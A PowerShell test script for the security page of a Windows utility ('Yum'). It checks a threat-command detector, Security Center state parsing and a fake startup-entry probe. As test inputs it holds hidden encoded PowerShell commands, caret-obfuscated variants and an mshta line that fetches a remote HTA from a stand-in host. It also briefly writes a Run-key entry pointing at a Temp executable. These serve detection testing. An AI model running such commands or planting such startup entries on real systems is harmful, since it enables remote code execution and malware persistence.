#requires -Version 5.1
# 5.18.0: Security (Core\Security.ps1). Read-only except one fake startup entry in this account (removed again).
$ErrorActionPreference='Stop'
$root=Split-Path -Parent $PSScriptRoot
. (Join-Path $root 'App\Bootstrap.ps1')
Initialize-YumConfig
$script:Yum.Config.Logging=$false
function Assert-That([bool]$Condition,[string]$Message){if(-not $Condition){throw $Message}}

# 1. Text checks (no system access).
Assert-That ((Test-YumThreatCommand 'powershell.exe -NoProfile -w hidden -enc SQBFAFgA') -ne '') 'An encoded PowerShell command is flagged.'
# 5.28.8 (GitHub #58): "/" or an en/em dash as the option dash, and carets cmd drops, are the same command.
foreach($c in @('powershell.exe /w hidden /enc SQBFAFgA',('powershell.exe {0}w hidden {0}enc SQBFAFgA' -f [char]0x2013),('powershell.exe {0}enc SQBFAFgA' -f [char]0x2014),'cmd /c p^owershell -w h^idden -e^nc SQBFAFgA')){
    Assert-That ((Test-YumThreatCommand $c) -ne '') ('#58 form is flagged: {0}' -f $c)
}
Assert-That ((Test-YumThreatCommand 'powershell.exe -File "C:\Program Files\Tool\a.ps1" -Environment prod') -eq '') 'A -Environment parameter is not an encoded command.'
Assert-That ((Test-YumThreatCommand 'cmd /c xcopy /e /i "C:\Data" "D:\Backup"') -eq '') 'xcopy /e is not PowerShell.'
Assert-That ((Test-YumThreatCommand ('"{0}\AppData\Local\Temp\upd.exe" /q' -f $env:USERPROFILE)) -ne '') 'A program started from Temp is flagged.'
Assert-That ((Test-YumThreatCommand 'mshta.exe http://evil.example/x.hta') -ne '') 'mshta with a web address is flagged.'
Assert-That ((Test-YumThreatCommand '"C:\Program Files\Steam\steam.exe" -silent') -eq '') 'A normal program in Program Files is not flagged.'
Assert-That ((Test-YumThreatCommand ('"{0}\AppData\Local\Discord\Update.exe" --processStart Discord.exe' -f $env:USERPROFILE)) -eq '') 'Discord''s normal updater in AppData\Local is not flagged.'
$ps=ConvertFrom-YumProductState 397568; $ps2=ConvertFrom-YumProductState 393472; $ps3=ConvertFrom-YumProductState 397584
Assert-That ($ps.On -and $ps.UpToDate -and -not $ps2.On -and -not $ps3.UpToDate) 'Security Center product state: on / off / out of date.'
$sample=@('Name                         Id                    Version   Available Source','----------------------------------------------------------------------------','Mozilla Firefox (x64 en-US)  Mozilla.Firefox       129.0     130.0     winget','7-Zip 24.08 (x64)            7zip.7zip             24.08     24.09     winget','2 upgrades available.')
$wg=@(ConvertFrom-YumWingetUpgradeTable -Lines $sample)
Assert-That ($wg.Count -eq 2 -and $wg[0].Name -eq 'Mozilla Firefox (x64 en-US)' -and $wg[0].Id -eq 'Mozilla.Firefox' -and $wg[1].Available -eq '24.09') 'winget upgrade table read (names with spaces).'

# 2. Live checks (read-only).
$sw=[Diagnostics.Stopwatch]::StartNew(); $checks=@(Get-YumSecurityChecks); $ms=$sw.ElapsedMilliseconds
Assert-That ($checks.Count -ge 6) ('Security checks run ({0}).' -f $checks.Count)
Assert-That (@($checks | Where-Object { $_.Name -eq 'Antivirus' }).Count -eq 1 -and @($checks | Where-Object { $_.Name -eq 'VPN' }).Count -eq 1) 'Antivirus and VPN are always reported (any brand).'
Assert-That (@($checks | Where-Object { $_.State -notin 'Good','Warning','Bad','Info' }).Count -eq 0) 'Every check has a known state.'
$mi=@($checks | Where-Object { $_.Name -like 'Memory integrity*' })
Assert-That ($mi.Count -eq 0 -or ($mi[0].State -eq 'Info' -and $mi[0].Advice -match 'undervolt')) 'Memory integrity is only "your call" (it blocks undervolting tools).'

# 3. Threat check finds a fake malware-style startup entry in this account.
$name='YumThreatProbe'+[guid]::NewGuid().ToString('N').Substring(0,8)
$run='HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
try{
    New-ItemProperty -Path $run -Name $name -Value ('"{0}\{1}.exe" /silent' -f $env:TEMP.TrimEnd('\'),$name) -Force | Out-Null
    $sw2=[Diagnostics.Stopwatch]::StartNew(); $f=@(Get-YumThreatFindings); $ms2=$sw2.ElapsedMilliseconds
    $hit=$f | Where-Object { $_.What -like "$name*" } | Select-Object -First 1
    Assert-That ($null -ne $hit -and $hit.Severity -eq 'High') 'An unsigned program started from Temp at sign-in is reported as high risk.'
} finally { Remove-ItemProperty -Path $run -Name $name -ErrorAction SilentlyContinue }
$after=@(Get-YumThreatFindings | Where-Object { $_.What -like "$name*" })
Assert-That ($after.Count -eq 0) 'The fake entry is gone again.'

# 4. Page files exist and the sidebar has the button.
$x=[IO.File]::ReadAllText((Join-Path $root 'UI\Xaml\MainWindow.xaml'))
Assert-That ($x -match 'x:Name="Security"' -and [IO.File]::Exists((Join-Path $root 'UI\Xaml\Security.xaml'))) 'Sidebar button and page exist.'

# 5. 5.27.8: Simple view = cards with their own fix button; Detailed keeps the list and the side panel.
$sx=[IO.File]::ReadAllText((Join-Path $root 'UI\Xaml\Security.xaml')); $sp=[IO.File]::ReadAllText((Join-Path $root 'UI\SecurityPage.ps1'))
Assert-That ($sx -match 'x:Name="SimpleSec"' -and $sx -match 'x:Name="DetailSec"' -and $sx -match 'x:Name="SimpleItems"' -and $sx -match 'Content="\{Binding ActionText\}" Tag="\{Binding\}"') 'Security cards exist with their own button.'
Assert-That ($sp -match "'SimpleSec','DetailSec','SimpleItems'" -and $sp -match 'SimpleItems\.AddHandler' -and $sp -match 'SimpleItems\.ItemsSource=\$rows') 'Security cards are wired.'
[xml]$sxx=Read-YumXamlText -Path (Join-Path $root 'UI\Xaml\Security.xaml'); $sw=[Windows.Markup.XamlReader]::Load((New-Object System.Xml.XmlNodeReader $sxx))
Assert-That ($null -ne $sw.FindName('SimpleItems')) 'The Security page loads with its cards.'; $sw.Close()
Write-Host ('SecurityTest passed. {0} checks in {1} ms; threat check {2} ms; {3}' -f $checks.Count,$ms,$ms2,(($checks | ForEach-Object { '{0}={1}' -f $_.Name,$_.State }) -join ', '))
